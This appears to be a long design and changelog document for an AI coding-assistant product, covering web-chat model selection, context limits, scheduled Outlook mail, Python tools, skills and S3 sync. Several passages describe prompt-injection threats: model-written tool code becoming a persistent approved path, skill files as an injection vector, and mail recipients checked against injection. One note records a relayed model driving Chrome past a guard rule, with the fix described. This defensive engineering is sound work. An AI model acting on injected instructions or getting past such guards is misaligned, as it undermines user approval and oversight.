- **Several models** (asked for: "make it adaptable to use different model in webchat"). `setupFor(setup, model)` is the one way to ask
  a given model: its own captured request (`captured`, kept by `keepModels` at a new capture), else the name put wherever the
  request names one (`modelPlaces`). The profile's model id is the web chat's own model name; `web-chat` means the one set in the
  panel. Through the chat window the page's request is rewritten once (`watchScript` `useModel`, same key rule as `MODEL_KEY`: keep
  the two equal), and `otherModel` says when that did not happen. `inAskedForm` reads calls as other families write them.
- **Several chats at once** (same release; reported: "it can be used with only one chat at a time"). chrome-devtools-mcp starts Chrome at
  its first call, so a second host's server reads as ready and only then says "already running for": `throughHolder` in the
  bridge goes to the relay on it (`isHeldElsewhere`) and stops offering itself; a relay that is not the holder answers `notHolder`
  and the asker tries the next. `askHere`/`readHere` never pass on - what the relay serves. `webchat/tabs.ts`: a question leases
  its tab in the tab's own sessionStorage (two servers can be on one Chrome): typed ones alone, direct ones shared. A new tab gets
  the sign-in headers from its sibling over a BroadcastChannel, never through Light Code. Relay: 4 at once (`AT_ONCE`).
- **What the page does not take goes in words** (VS Code 0.295.0, host 0.279.0, Fire Code 0.189.0, Fire Open Code 0.3.65; asked
  for: "describe the attachment to web chat agent, same for image too ... make use of vision model"). `webchat/describe.ts`
  `FileReader`: a document's text, a picture described by the vision model, else a chat model that sees images, never the web
  chat; kept by content, since every step needs it. Used by `ask_web_chat` and the driver, only on "Nothing was sent". The
  approval says it may happen. A file with neither is named as missing. `look_at_image` is offered while the web chat drives.
- **When the web chat is full** (VS Code 0.296.0, host 0.280.0, Fire Code 0.190.0, Fire Open Code 0.3.67; asked for). `webchat/limit.ts` is the one owner of telling so
  (`limitInError` loose, `limitInAnswer` strict; an allowance - "try again tomorrow" - is never one). `askHere` renews the ids in the request, then the window
  afresh, asking the same question again only because it was refused for length. Still full is `WebChatFull`, worded for `isContextOverflow`, so the loop hands off
  **only with the checkbox ticked** (the user's correction: never on by itself). `webChatStartsNew`: a chat's first question starts a new conversation there.
  Refused lengths are kept per model (`limits`). `mayHandOff` replaced the "earlier message" rule for every model: a first turn may hand off after 4 steps
  of work, at most 5 in a row. `handoffFacts` takes the user's words out of an earlier handoff. `webChatLimit.test.ts` runs a filling web chat.
- **Not verified against the office's web chat.**

## 12cg. Every provider under OpenCode, and one web chat Chrome (VS Code 0.293.0, host 0.277.0, Fire Code 0.187.0, Fire Open Code 0.3.63)

Reported from Fire Open Code: "Web chat cannot be used as assistant", "mtls and outh providers are not available", and "Ask
web chat opens blank chrome , please make it use the setup done in fire code".

- **`opencode/modelGateway.ts`**: a provider OpenCode cannot reach itself (`needsHost`: Apigee mTLS, token command, web chat,
  Copilot, its own chat address or extra fields, or certificates in Settings → Network) is written into the layer with the
  host's loopback address, `/api/opencode/models/<profile>/...`. The per-start tools token is its "API key"; the server takes
  it from whichever header that wire format's client uses. A gateway request is **passed on unchanged** with the
  `AuthStrategy`'s headers and TLS (one 401 retry) - never re-encode it, or OpenCode's caching and thinking change. Only the
  profile's own chat address is reachable. The web chat and Copilot (`HostLanguageModels`) are spoken as OpenAI SSE, with
  keep-alive comments, estimated usage, and refusals as **400** (OpenCode retries a 5xx, which would ask twice).
- **OpenCode asks its model for a title** in every new conversation; for the web chat `titleAskedFor` answers it here. The two
  prompts it knows are 1.x's and 2.5.1's own words - a new major version may need another.
- **The web chat's Chrome server was relayed to OpenCode**, whose model then drove it onto a blank page, past guard.ts rule 6.
  It is left out of the layer (`webChatServer`) and `relayView`/`callRelayed` refuse a reserved server.
- `WebChatSetup.chrome` keeps that server as it is started where it was set up; Fire Open Code starts that one whatever its
  own settings hold (`withWebChatChrome`), and asks through Fire Code's open session first. Never kept from a workspace file.
- Verified with the real OpenCode 2.5.1 (`LC_OPENCODE_E2E=1`, its own XDG folders) against a server demanding a client
  certificate, and with a stand-in web chat model running a tool. **Not verified against the office's gateway or web chat.**

## 12ch. The context limit of every model, learned and remembered (VS Code 0.297.0, host 0.281.0, Fire Code 0.191.0, Fire Open Code 0.3.68, JetBrains 0.4.87)

Asked for: "I like the idea of remembering the context limit and use it in future sessions, can we apply for all the models under existing
providers too? And token used status in the chat should utilise it too". `providers/modelLimits.ts`: `<personalDir ?? storageDir>/model-limits.json`,
keyed like `model-choices.json`. Switch `learnContextLimits` (absent = on, asked for so), in the opened token bar.

- **`windowOf(config, profile)` in the bridge is the one way to a model's window** (`sizedNow` without asking the server). Never go to
  `resolveModelCapabilities(...).contextWindow` for a decision. It replaced six copies of one expression; `withReportedWindow` is gone.
- The loop reports every request (`onRequestSize`) and goes by the window it is answered with. A refusal that names a number is that number;
  one that does not is 90% of what was sent, never under what the model took this session. `ALLOWANCE` (rate limits) teaches nothing.
- **What was learned is kept with what it contradicted** (the user's setting, the server's report) and dropped when either now says something
  else, when the model takes more, or by **Forget it**. So a learned limit beats a *larger* number set by hand: this reverses "a window set on
  the profile wins over both", and the user confirmed it ("it can be overridden"), in both directions.
- A window taken past without a refusal is `atLeast`: known to be larger, so nothing is compacted or handed off for it.
- `windowFrom` goes with `contextUsage` and `capabilities`; the bar never shows a guess as a limit. The count ratio (`calibrate`) is kept too.
- The web chat keeps its own (`withLearnedLimit`), since it counts characters. OpenCode: `learned` in the layer, taught by `session.error`.
  **OpenCode 2's own error event is assumed to carry `error`, not seen.**

## 12ci. A schedule that emails, alerts in its report, and failed AutoSys jobs looked up again (VS Code 0.298.0, host 0.282.0, Fire Code 0.192.0, Fire Open Code 0.3.69, fire-fs 1.11.0, JetBrains 0.4.88)

- **Sending mail, for schedules only** (asked for: "it should be able send email from user's outlook. It can take pre approval"). This reverses
  §12k for one case. `outlook_send_email` (`tools/outlookSend.ts`) is made by `scheduleOnlyTools` in the bridge, never registered for a chat or a
  feed's agent. The approval is two halves on the schedule (`schedule/mail.ts`): the tick and `emailTo`. **The address list is the boundary**: what
  a run reads may be an injection, so recipients are checked in code and one unapproved address sends nothing. `withCheckedMail` checks again
  host-side; `withoutMailPermission` keeps it out of exports and imports. A dropped `emailTo` (older window) means no tool.
- **Never twice.** Once Outlook may have taken a message nothing retries it: `outlook_send` drops the error code (so `with_retry` stops), except
  "busy", which never started; the tool remembers recipients + subject for the run. Files missing or names unresolved: nothing is sent.
- **`alerts_now`** (Fire Code op `alertsNow`, `alerts::alerts_now`): every feed's colour and alerts with their state. The other alert tools ask the
  index, which does not know what is open or acknowledged here, and need a feed's name.
- **AutoSys jobs behind open problems** (`monitoring/jobCheck.ts`, executor `jobCheck`, Rust `check_jobs`, `FeedAgent.check_jobs`, on by default;
  asked for: "recheck the job status using autosys tools to auto clear it"). The agent sees an alert once and a rerun job often sends no success, so
  this looks by itself. **AutoSys, not a model, says which name is a job and whether it ran**; a model is asked once, when it has recovered, whether
  the alert is about that run. A run already seen can only be ended by a *different* one, since AutoSys times carry no zone; the clock counts on the
  first look only. A refused sign-in stops it for six hours (lockouts). The agent also always has five read-only AutoSys tools (`AGENT_JOB_TOOLS`).
- `postSchedules` reads the settings first: its tool list came from empty defaults on a panel's first request.
- **Not verified**: a real send from Outlook (none is sent from here), or a live AutoSys.

## 12cj. The web chat's limit, its models, and the assistant fixing its setup (VS Code 0.299.0, host 0.283.0, Fire Code 0.193.0, Fire Open Code 0.3.70, JetBrains 0.4.89)

Reported: "it is always showing 100 k as limit", "this makes the chat to handoff automatically whenever 100k is reached", and "it is not
listing available models, and I am not able to change the model, I asked you to provide a way for agent to study and fix it".

- **`webChatSize` (webchat/driver.ts) says how a size is known; `guess` is never a limit** (`contextWindowKnown: false`, so nothing hands off or
  compacts for it, and it is not given to OpenCode). `sizedNow` reads it live from the setup - never cache a web chat window in
  `reportedWindows` again: another window's change was not seen. `contextTokens` (panel) and the provider's own box are one size: saving
  the panel's clears the provider's. A size on the provider was lost when a chat picked another model of the web chat (`withProfileModel`).
- **`ModelPlace`** (webchat/setup.ts): a field `modelPlaces` does not know, a piece of the address (**`backendOf` is the one way to the backend
  address**; only the path changes, never the site), or the page's own picker (`chooseOnPage`, before typing, so always the chat window).
- **`webchat/models.ts`** finds them from Chrome's own record of what the page loaded (`list_network_requests` / `get_network_request`,
  formats checked against 1.13.0: bodies cut at 10,000 characters, headers never returned) - no request of ours - and from the picker, opened
  and closed. Only the page's site and the approved backend's are read. A place in the address is never chosen by the button: it changes what was approved.
- **`study_web_chat` / `setup_web_chat`** (webchat/setupTool.ts): the second always asks, is never scheduled, asks one question and restores the
  old setup when that fails. Offered only where the web chat's Chrome is connected.
- `askHere` read a cached setup, so a window answering for others kept the old model. It reads the file each time now.
- `chromeReal.test.ts` "finds the models" runs both ways in real Chrome. **Not verified against the office's web chat.**

## 12ck. Following the model selected on the web chat page (VS Code 0.300.0, host 0.284.0, Fire Code 0.194.0, Fire Open Code 0.3.71, JetBrains 0.4.90)

Asked for: "Possible to make it respect the model selected in web chat too?" `webchat/pageModel.ts`.

- **`followsPage(setup)` owns it**: on until a model is chosen here (`followPage` absent and no `modelOverride`), and only where a model can be
  asked for. `followWebChatPage` in the bridge looks before each question a chat asks with no model of its own, and before the approval of
  one, so what is approved names it. `modelOverride` is then the last one seen: everything that shows or sizes a model reads that as before.
- **Told, never guessed** (`decidePageModel`): the picker's words, read without opening it, matched to a known model or its title (`labels`, from
  its model list); else the model named in the last message the *user* sent there (`state.pageModel`, needs a trusted key or press, never
  one of ours - `state.own`). Unclear: the last one stays and the panel says why.
- Choosing on the page for one chat (`chooseOnPage`) changes what the user sees there, so `__lcPicked` in the page keeps the user's own choice; it goes
  when they pick that model themselves. Never open a tab, or Chrome, just to look.
- `limitKey`: a learned length belongs to the model followed, not to `web-chat`. `pickerParts(label, names)` recognises in-house names.
- **chrome-devtools-mcp wraps what a script returns in a ```json fence, and an answer with code holds fences of its own**: read it with
  `scriptResult`, never a regex up to the next fence (reported: the assistant failed the moment it wrote code; VS Code 0.300.1, host 0.284.1,
  Fire Code 0.194.1, Fire Open Code 0.3.72). Stand-in Chromes in tests must wrap as the real one does - returning bare JSON hid this.
- `chromeReal.test.ts` "follows the model" uses genuine clicks and keys. **Not verified against the office's web chat.**

---

## 13. Python interop and skills (phase 9)

Two distinct mechanisms. **Do not share an implementation** — a skill is text injected into
context; a tool is code that executes. Same discovery patterns, completely different trust
models.

### Dynamic tools

The model can create, update, and delete Python tools during a chat.

- One file per tool. Entry point named `run`. Tool name from filename.
- **File is the source of truth.** Dependencies in a PEP 723 inline block (uv reads it
  natively). Schema derived from type hints via `pydantic.TypeAdapter(run).json_schema()`;
  description from the module docstring; parameter docs from Google-style `Args:`.
  Never hand-maintain metadata — it drifts within a week.
- `.registry.json` is a **generated cache** keyed by content hash. Gitignored. Never
  hand-edited.
- **Persistent worker process** per workspace, JSON-RPC over stdio, `importlib.reload` on
  change, per-call timeout, kill-and-restart on hang. This implies a **single shared venv**,
  so cross-tool dependency conflicts are possible — a documented, accepted tradeoff.
- **Validate before registering:** `ast.parse`, import, generate schema. On failure return
  the traceback to the model to fix.
- Registered as a third tool provider alongside built-ins and MCP, reusing the same
  registry, namespacing (`py__*`), and approval.

### Security — this is the sharpest surface in the project

Everything else gates *calling* a tool. This makes the **body** model-authored, so an
injected instruction can create a persistent, later-auto-approved code path.

- **Create/update requires approval showing full source diff.** Ground truth.
- **Content hash pinned** in the registry; refuse to load on unapproved change.
- **Tools directory defaults inside the workspace** (`.lightcode/tools/`) so changes land
  in git and get code-reviewed. This is a real mitigation.
- **Never pass provider API keys into the Python environment.** Minimal inherited env.
- **`python.env` declares what a tool *is* given** (0.65.0, requested: tools need to be told where
  an internal system is and who is asking). Names and values applied to every Python child — the
  worker, `uv venv`, and a dependency install — so one declaration covers every tool instead of
  each tool carrying a host and a token in its source, where they land in the workspace, get
  committed, and have to be edited in all of them at once when one changes.
  - **It adds to the allowlist and never replaces it.** A real Python child was measured seeing
    the declared variables and *not* a planted `OPENAI_API_KEY` (`envWorker.test.ts`) — worth
    checking by running it, because a feature whose job is to put things into that environment is
    exactly the one that could quietly widen it.
  - **One owner, `PythonManager.childEnv()`.** The expression was written out at three spawn
    sites already; a fourth, or a change made at two of the three, gives some Python a different
    environment from the rest with nothing to see. `env.test.ts` reads `manager.ts` and fails if
    `minimalPythonEnv` is called anywhere else — the defect is a *missing call*, so no test of
    the owner can see it.
  - **A value may be a secret**, held in secret storage under `python:env:NAME` and never in
    config (§15). Same reasoning that removed `env` from `TokenCommandInput`: env vars for tools
    are overwhelmingly credentials, so offering only plaintext is inviting a token into
    `config.json`. It is write-only across the bridge (invariant 7), which makes "the box is
    blank" mean *unchanged* rather than *cleared* — read the other way, every save from the tab
    would wipe every token on the way past, including a save about the timeout.
  - **The worker restarts when the declaration changes.** A child takes its environment at
    construction, and this worker is deliberately long-lived, so without that a saved variable
    would apply at the next window — which from the outside is the setting not working.
  - **A secret with nothing stored is named** in the tab. Otherwise it surfaces as whatever the
    tool's library says about a missing credential, which points at the tool.
  - Covered by invariant 5 already, and load-bearing rather than incidental: `PATH` is among the
    names, so a repository able to write here could choose which interpreter ran.
- `uvPath`, `toolsDir`, `venvPath` are user-scope only (invariant 5).
- Network egress from tool code is uncontrollable without a real sandbox. Document it.
- **Opt-in by default**, with `dynamicTools: "off"` supported.

### Skills

Markdown with frontmatter (`name`, `description`).

- **Only `name` + `description` go in the system prompt.** Bodies are read on demand via
  the existing `read_file` — no dedicated `load_skill` tool needed. This keeps baseline
  cost at a few tokens each and lets skills reference other files and grow arbitrarily.
- **The Skills tab names the standing-instructions skill, or offers to create it** (0.43.0). The
  flag shipped with no way to see or set it, which made a per-request cost invisible and
  hand-edit-only — and `always: true` mistyped does nothing at all, silently.
- **A skill with `always: true` in its frontmatter is injected in full, every session** (0.41.0,
  user-requested as "a master skill"). It bypasses both the summary list and retrieval, because a
  standing instruction that only arrives once the model suspects it needs one has arrived too
  late to change the decision. Paid for on every request, so it is opt-in and should be short.
- **Two file layouts are read**: `skill-name.md`, which is what `write_skill` produces, and
  `skill-name/SKILL.md`, which is what Claude and Claude Code use. The second was added
  2026-09-01 because a folder of skills copied from there was *entirely invisible* with no error
  anywhere — reported as "I don't see the existing skills listed". The folder names the skill
  unless frontmatter says otherwise. The folder watcher is recursive for the same reason.
- A skill file is a **persistent prompt-injection vector** — prose nobody code-reviews.
  Writes go through approval; plain markdown in git is the main defence.

### Skills carry reference files (0.97.0)

Requested for what a skill cannot hold in prose: *"some skills may need reference files, like an
excel template ... agent can use that template to fill some info and give the file back to user"*.
`skills/files.ts` keeps them in the skill's own folder, so they travel with it into git, into a
shared folder and into a colleague's checkout.

- **Not indexed, and that is the point.** A `.xlsx` is a zip; embedding one produces a vector for
  a compressed archive, which is not wrong so much as meaningless, and it would sit in the corpus
  competing with real answers. On a team alias (§12g) it would put a colleague's template
  *contents* into a shared index nobody expected to hold file contents. What is indexed is the
  **description** — one line of prose per file, written into the skill's body where the existing
  machinery already finds it. Required, unlike an image's, because a file nobody described is a
  file the model will never know to reach for: present on disk, absent in every way that matters.
- **`use_skill_file` copies; it never returns contents.** A template is opened by Excel, filled in
  and handed back — none of that wants the bytes in the transcript, and a 300KB workbook base64'd
  into context would be expensive and useless. It always writes a *new* file in the workspace and
  never opens the skill's own copy for writing: filling in the original destroys the template for
  the next person, and on a shared folder for everyone, silently, because a filled-in spreadsheet
  still looks like a spreadsheet.
- **It is an `edit`.** It creates a file in the workspace, possibly over one already there, so it
  goes through the approval gate and behind the checkpoint — and the preview says plainly when
  something will be replaced, which is the part somebody needs to see. `write: true` on
  `resolveToolPath`, so the copy lands inside the workspace whatever destination is asked for.
- **The "how to get it" line lives in the skill body, not only in the tool description.** A model
  that has found the skill has found that text, and the next thing it needs is how to obtain the
  file. Without it the model calls `read_file` on a workbook and reports that the template is
  corrupt.
- **Appended by heading, not by name.** Unlike images: a file is referred to by name in ordinary
  sentences ("fill in template.xlsx"), so name-matching would read a mention in prose as a listing
  and drop the block saying how to obtain it.
- **`delete_skill` now removes the folder, not just `SKILL.md`.** It left the pictures and files
  behind — invisible, because nothing loads them without a skill, and unbounded, because a
  template is measured in megabytes.

**A live bug in the shipped image path was found by writing this.** `copySkillImages` confines
against the skill's own folder, which `resolveSkillPath` never created — so the *first* skill
written with pictures failed with a containment error naming two paths, one plainly inside the
other. It survived because every image test was about strings; nothing had ever exercised the
copy. Both helpers `mkdir` first now, and `images.test.ts` has a real-filesystem test.

---

### Skills in a bucket, and how one is removed (0.98.0)

A bucket folder joins the skill search path as **one more read-only extra**. That is the whole of
what "keep skills in S3" changes: the files are mirrored to disk under `storageDir` and nothing
downstream — the loader, the watcher, the tab, the documentation index, team publishing — learns
that S3 exists. Teaching five places to understand a second kind of storage is five places that
have to agree, which is §19's most expensive recurring bug.

- **The mirror is a cache**, at `<storageDir>/s3/<connection>/skills-<prefix digest>`. Deleting it
  loses nothing: the next sync fetches it again. The prefix is part of the path so changing
  `skills.prefix` gives a *fresh* folder rather than merging — and since the sync never deletes,
  merged would mean skills from an abandoned prefix loading for ever with nothing to say why.
- **`syncFromS3` is download-only and never deletes, locally or remotely.** A half-finished sync
  that had already emptied the folder would take somebody's skills away over a network blip.

### Python tools live in more than one folder now (0.99.0)

**This reverses §13's "tool folders stay singular", and the objection it rested on turned out to be
wrong.** That decision said read-only extras would need a second approval-hash store outside
`.registry.json` — §15's two-stores-that-diverge problem, on the sharpest surface in the project.
They do not. **Each folder carries its own `.registry.json`**, written on this machine when the
user approves, so there is one store per folder and never two describing the same thing.

What that buys is the security property intact, per folder:

- A `.py` synced out of a bucket arrives with **no registry entry here**, so it is `unapproved` and
  never loads. A file appearing on disk is still not enough to run it.
- A synced *change* breaks the hash recorded in that folder's own registry and is refused until
  somebody reads it and approves it again.
- Approval is therefore **per machine**. A colleague publishing a tool cannot cause it to run on
  anybody else's machine, which is the whole question for executable code arriving from a bucket.

The rest follows the skills folders exactly, because it is the same shape: a search path where the
**first entry is the only writable one**, earlier folders win a name collision, and a shadowed tool
is reported rather than dropped. `delete_python_tool` refuses a tool that lives in a read-only
folder and says where it lives — one person's assistant must not remove a tool every colleague
depends on. Creating one of the same name is *allowed*, and shadows, which is how somebody fixes a
colleague's tool locally without editing everyone's copy.

`create_python_tool` publishes through `onToolSaved`, the same hook and the same rules as
`write_skill`'s `onSaved`: only to the folder marked `publish`, never to a read-only connection,
and a failure is **reported in the tool result rather than thrown** — the file is on disk, approved
and callable, and losing that because a bucket was unreachable would be the worse outcome.

**Approving them happens in the chat, and saying no is recoverable** (0.100.0). A tool synced from
a bucket is useless until it is approved, and the moment anybody discovers that is the moment they
asked for something and it could not be done — the Python tab had listed refused tools all along
and nobody was looking. So the list sits above the composer until it is dealt with.

- **Derived state, not a posted message.** Rendered from the Python status the panel already
  receives, so it appears when a sync brings something down, survives a reload, and clears itself
  when the list empties. A message would have to be cleaned up by somebody.
- **"Approve all" shows every source first.** §13 asks that a human sees the source once, not that
  they click per file — so a bulk action is legitimate exactly when the code was on screen, and the
  button expands all of them before it will approve anything. Two clicks instead of one, and the
  difference between them is whether anybody could have read it. `PendingToolApprovals.test.tsx`
  pins that, because it is the whole of what stands between a bucket and running code.
- **Declining deletes nothing.** It records `name -> hash of what was read` in
  `python.declinedTools`; the file stays and that entry is what hides it, so Restore costs nothing
  and needs no download. A judgement made in a second has to be undoable in one.
- **Pinned to the hash, not the name.** A version published later comes back for review on its
  own, because the "no" was about the bytes somebody read. A name-only list would suppress every
  future version of a tool, invisibly — which is the failure mode worth avoiding here.
- **The decline is checked before the approval**, so "approved once, declined later" stays hidden:
  the most recent decision is the one that must win.

**How this was found is the part worth keeping.** `s3.tools` shipped configurable, syncing, and
reported in the S3 panel — with nothing on the other end. `mirroredToolsDirs` was computed and used
for one line of UI, and never handed to `PythonManager`. Everything looked present: a config key, a
sync, a panel saying "Copied to:". The commit that built the mirror had said in its own words that
this was future work — *"which is how skills and Python tools **will** live in a bucket"* — and
nothing in the running product repeated it. It surfaced only because an animation claimed the
feature and somebody asked whether it worked. `python/sharedWiring.test.ts` reads `bridge.ts` and
fails if the folders stop reaching `configure`, for the reason `config/retrieval.test.ts` does: a
decision that never reaches its owner is invisible to every test of the owner.

**Deleting from a bucket was deliberately absent and is now a button** (`s3/remove.ts`), because
the honest answer to "how do I remove this skill" had been "in the AWS console". Four rules hold
it, and none is incidental:

- **`S3Client.remove` is the only destructive call in `s3/`, and `remove.ts` is its only caller** - with one
  later exception, the usage roll-up deleting an install's own day shards after verifying their month (§12ag).
  Everything else is GET and PUT, which is what made it structurally impossible to lose a
  colleague's file. That property is gone, so what replaces it is that nothing *automatic* can
  reach the call: no sync, no refresh, no reconcile. A person presses a button.
- **No tool calls it.** `delete_skill` stays rooted at the writable folder. Deleting a colleague's
  shared skill is not something a model should initiate on its own reasoning — the approval gate
  would show it, but the act belongs to a person reading the list.
- **Two steps, and the second deletes exactly the keys the first displayed.** Invariant 8 applied
  to a delete: the confirmation is the literal list of objects, not a count and not a description.
  It fails in the safe direction — a colleague adding a file in between means that file survives,
  which is a visible orphan rather than a deletion nobody was shown.
- **The keys are re-checked host-side**, because they arrive from the UI and "the UI would not
  send that" is not a boundary. `belongsToSkill` is exact rather than a prefix test: `deploy` must
  never take `deployment.md`, and short names that prefix longer ones are the normal case, so that
  mistake would be found by somebody else, later, with nothing to say what happened.

Two consequences worth stating plainly:

- **The local copy is removed after the bucket copy, and that half is not optional.** The sync
  never deletes, so a skill gone from the bucket and left on disk would keep loading, keep being
  indexed and keep appearing in the tab for ever — the worst of both, since the colleague's copy
  vanishes and yours does not. It is best-effort and reported: the authoritative copy is already
  gone, and failing the whole operation over a locked file would say the delete did not happen
  when it did.
- **The tab distinguishes "read-only on disk" from "deletable in the bucket"**, which are not the
  same thing, and says *why* when a skill genuinely cannot be deleted — an unusable connection, a
  read-only one. A missing button with no explanation is what left somebody with no way to remove
  a skill at all.

**Admin-only on the Node host.** `deleteSkillFromBucket` is caught by the `delete*` prefix rule;
`previewBucketSkillDelete` is named in the list, since `preview*` is not a mutating prefix and
reading what is in a shared bucket folder is not a normal user's business either.

**Not verified against a real bucket.** The client, the key rules and the failure paths are
covered by tests against a fake; a DELETE against a live S3 has never run.

---

## 14. Node host and browser UI

**Built.** `apps/host` — `npx @chosengeneration/light-code` starts a server on 127.0.0.1 and opens the
browser over the same core, the same bridge and the same `packages/ui`. Every requirement
below is implemented and verified against the running process, not merely reasoned about;
`apps/host/src/security.test.ts` pins the checks and `docs/hosting.md` is the operator
documentation.

**The npm name is scoped because `light-code` was already taken** by an unrelated package.
The installed command is still `light-code`. Scoped packages default to restricted, so
`publishConfig.access: "public"` is set — without it the first publish 402s asking for a
paid plan, which reads as a billing problem rather than a missing flag.

### The host has a smaller feature set than the extension (2026-09-11)

Asked for directly, and the fence is theirs: *"i want to reduce features in node"*, *"please all
these changes are only for node host only"*, *"please dont touch extension, they are in good
shape"*. So none of this is a deletion. `packages/core` and `packages/ui` are shared, and a
deletion would reach the extension, where these features are in daily use.

**The mechanism is that a host declares what it offers, and absent means offered.** Three optional
`HostServices` fields (`httpClient`, `offersOffice`, `expertMode`) which the extension supplies
none of, so its behaviour is byte-identical to before. `apps/host/src/noOffice.test.ts` and
`providerExpert.test.ts` each end by asserting the extension declares neither — that is the half
that keeps "node only" true as this grows.

- ~~**No Excel, no Outlook, no mail index**~~ (`offersOffice: false`) — **revised 0.89.0.** The
  argument below is unchanged and is only true of a *server*; the premise changed. The Node host
  also runs on a person's own Windows machine — somebody who can install Node but cannot reach a
  registry to install the extension — and there Excel and Outlook are exactly as reachable as they
  are from the extension, because it is the same desktop and the same session. So the decision is
  made from what actually separates the two cases: `offersOffice: options.shared !== true`, reading
  the same flag the role split reads. A shared server keeps precisely the behaviour it had, and the
  platform half is unchanged because `officeAvailable()` still requires Windows. The original
  reasoning follows. Both attach over COM to an
  application on somebody's *desktop*, which a service account has no route to even on Windows,
  and a mailbox belongs to a person rather than to the account the process runs as. The tools are
  not registered and the Outlook tab is **not listed** — absent beats present-and-apologising, the
  same rule the tools already followed.
  **Six `officeSupported()` calls became one `officeAvailable()`**, because the platform check was
  one question asked in six places. That was fine while the answer was only ever "is this
  Windows"; a second term makes six call sites that must each learn about it, and the one that did
  not would leave a tab, a timer or a tool behind.
- **The expert is a configured provider profile** (`expertMode: 'profile'`), not the Claude CLI —
  *"claude may not be the expert any more, it could be any LLM that is configured as expert"*.
  There is no `claude` binary on a server, and the gateway answering the chat already has a
  stronger model behind it. `expert.profileId` names it; a profile that no longer exists means **no
  expert**, never a fall back to the chat model, because the point of an expert is a *second*
  opinion and asking the model that is already stuck produces advice with nothing to distrust.
- **All of §12b's cost machinery belongs to the CLI expert alone.** No budget, no per-consultation
  cost, no savings figure, no session resume, no keep-alive, no pricing measurement — *"cost is no
  longer an issue"*. Every one of those exists because the CLI charges per call and prices a cold
  start an order of magnitude above a resumed one. **Rendering them zeroed would be worse than
  omitting them:** a spend cap over something nothing meters looks like protection and is not, and
  a savings figure derived from a price nobody measured is a number that gets believed. That is
  §12b's own rule about reporting a floor rather than a guess, applied by leaving the controls out.
- **Two tools rather than one with a flag**, and it is the descriptions that force it. The CLI
  expert reads the workspace, continues one conversation, and costs a measurable amount — so it
  tells the model to spend carefully and that a follow-up is cheap. None of that is true of a
  profile, and a description carrying it would make the model hoard consultations that cost
  nothing and expect a memory that does not exist. The *name* stays `ask_expert`, because the
  approval gate, the transcript, `recall_expert_advice` and the Junior guidance all refer to it.

### The host carries itself: `--export-pkg` and `--export-code` (0.89.0)

Asked for by somebody whose colleagues can install Node but cannot reach an artifactory, and who
cannot reach GitHub from the office. Two flags, one idea: **the bundle carries everything it
needs and everything it is made of.**

- **`--export-pkg [file]`** writes a copy of the running bundle. It copies `__filename` rather
  than a build artifact kept for the purpose, so nothing can go stale - what is handed over is
  byte-for-byte what just ran, which is the failure mode that once put a dead `extension.js` in a
  VSIX. Verified by running the copy in an empty directory: it served the page, the 960 KB
  browser bundle and a guide SVG with no `node_modules` present.
- **`--export-code [dir]`** writes the Node half of the repository, gzipped into the bundle
  (6 MB of source to 1.7 MB). Files rather than an archive, because the person on the other end
  wants a working tree. It refuses a directory that is not empty: it writes six hundred files,
  and this is the machine with no `git` to undo them with.

**The bundle is CommonJS now, and the extension on the output file is load-bearing.** Node decides
a file's module kind from its extension, so an ESM bundle named `light-code-pkg` fails with
"Cannot use import statement outside a module" - a baffling error for somebody handed a file and
told to run it. CommonJS runs under any name, which is why `node light-code-pkg` works as asked.
Inside the package the output must be `dist/cli.cjs`, because `apps/host` is `"type": "module"`
and Node reads the nearest manifest before it reads the file.

**The client assets are inlined and no longer shipped beside the bundle.** They were the last
thing read from disk; with them in, `dist/cli.cjs` needs nothing next to it. Both stubs
(`generated/clientAssets.ts`, `generated/sourcePack.ts`) are empty in the repository and replaced
by esbuild plugins - committing the real ones would put megabytes of base64 into every diff -
and `sourcePack.test.ts` fails if either stops being empty.

**Two defects the round trip found, neither visible by inspection:**

- **`.tsbuildinfo` was packed.** TypeScript's record of what it has already compiled, consulted
  by `composite` projects before doing any work - so a packed one made `tsc` report success and
  emit **nothing**, leaving `packages/core` with no `dist` and `packages/ui` unable to resolve
  `@light-code/core/browser`. The error pointed at a module that was plainly present, which sends
  you looking at the import rather than at the build.
- **Importing `cli.ts` started a server.** `main()` ran at module scope, so a test that imported
  `writeSourceTree` bound a port and printed a launch URL into the test output. Nothing failed,
  which is what made it worth fixing. Guarded with `require.main === module`, behind `typeof`
  checks because the tests run the file as ESM.

The way both were found is the point: the exported tree was installed, built, run and tested. No
reading of the file list would have shown either.

**The two operator documents lagged the release by a version, and each asserted the opposite of what
shipped** (fixed 2026-09-21, when the user asked whether they were current). `docs/hosting.md` said
"No Excel, Outlook or indexed mail ... They remain in the VS Code extension", which had become false
for anybody running the host on their own Windows desktop, and neither it nor `apps/host/README.md`
mentioned the export flags at all. **A document that states the negative of a shipped feature is
worse than one that omits it** — somebody reads it and stops looking. The exclusion is a property of
`--server`, not of the Node host, and both now say that. Note `docs/hosting.md` is baked
(`generated/operatorGuide.ts`) and a test asserts the two match byte for byte, so
`scripts/generate-operator-guide.mjs` has to run with the edit.

Writing it also caught a **claim that was about to be invented**: a draft said search could be
restored by putting `rg` on the `PATH`. `resolveRipgrep()` only tries `require('@vscode/ripgrep')`
and never consults `PATH`, and `--export-code` does not help either because the build installs with
`--ignore-scripts`, so the binary is never fetched. On a machine with no route out there is no
search, and the guide now says exactly that. **Check the resolver before documenting a remedy** — a
plausible workaround that does nothing costs the reader more than an honest limitation.

### Identity and credentials from the operator's own Python (2026-09-11)

Requested for a host whose own libraries are the only thing that knows who is logged in and where
the passwords are. Two flags, two functions, one shape:

    light-code --identity-tool whoami.py --credential-tool creds.py

- **`run() -> str` names the user.** Settings, secrets and history are filed under it.
- **`run(name) -> str | dict` fetches a credential.** A secret stored as `tool:<name>` is fetched
  on use instead of being kept on disk; `tool:<name>#field` picks one field of a pair.

**Both run before any session, from operator settings, never through the tool registry.** That is
not a convenience: registered Python tools live behind `python.toolsDir`, which is read from
config, which is stored *per user* — so resolving the user through the registry means reading the
config of a user you have not identified yet, and that circularity has no good end.

- **The credential function is a secret *source*, not a tool the model can call.** Every place that
  needs one — the gateway key, a cluster's username and password, a certificate passphrase, an MCP
  server's environment — already resolves through `SecretStore`, so putting it behind that
  interface covers all of them and teaches nothing downstream a new concept. A tool the model
  called would put the password in the transcript, the task history and whatever it said next.
  `credentialWiring.test.ts` asserts `bridge.ts` has never heard of it.
- **What is stored is a pointer, not a secret**, so the secrets file holds only names of things to
  go and ask for. It *wraps* rather than replaces, so a key typed into the interface still works
  beside one from a vault.
- **A chatty import must not be mistaken for the answer.** Internal libraries print licence
  notices and deprecations, and reading "the output" would file somebody's whole configuration
  under a log line while looking like it had worked. Both wrappers print the value behind a marker
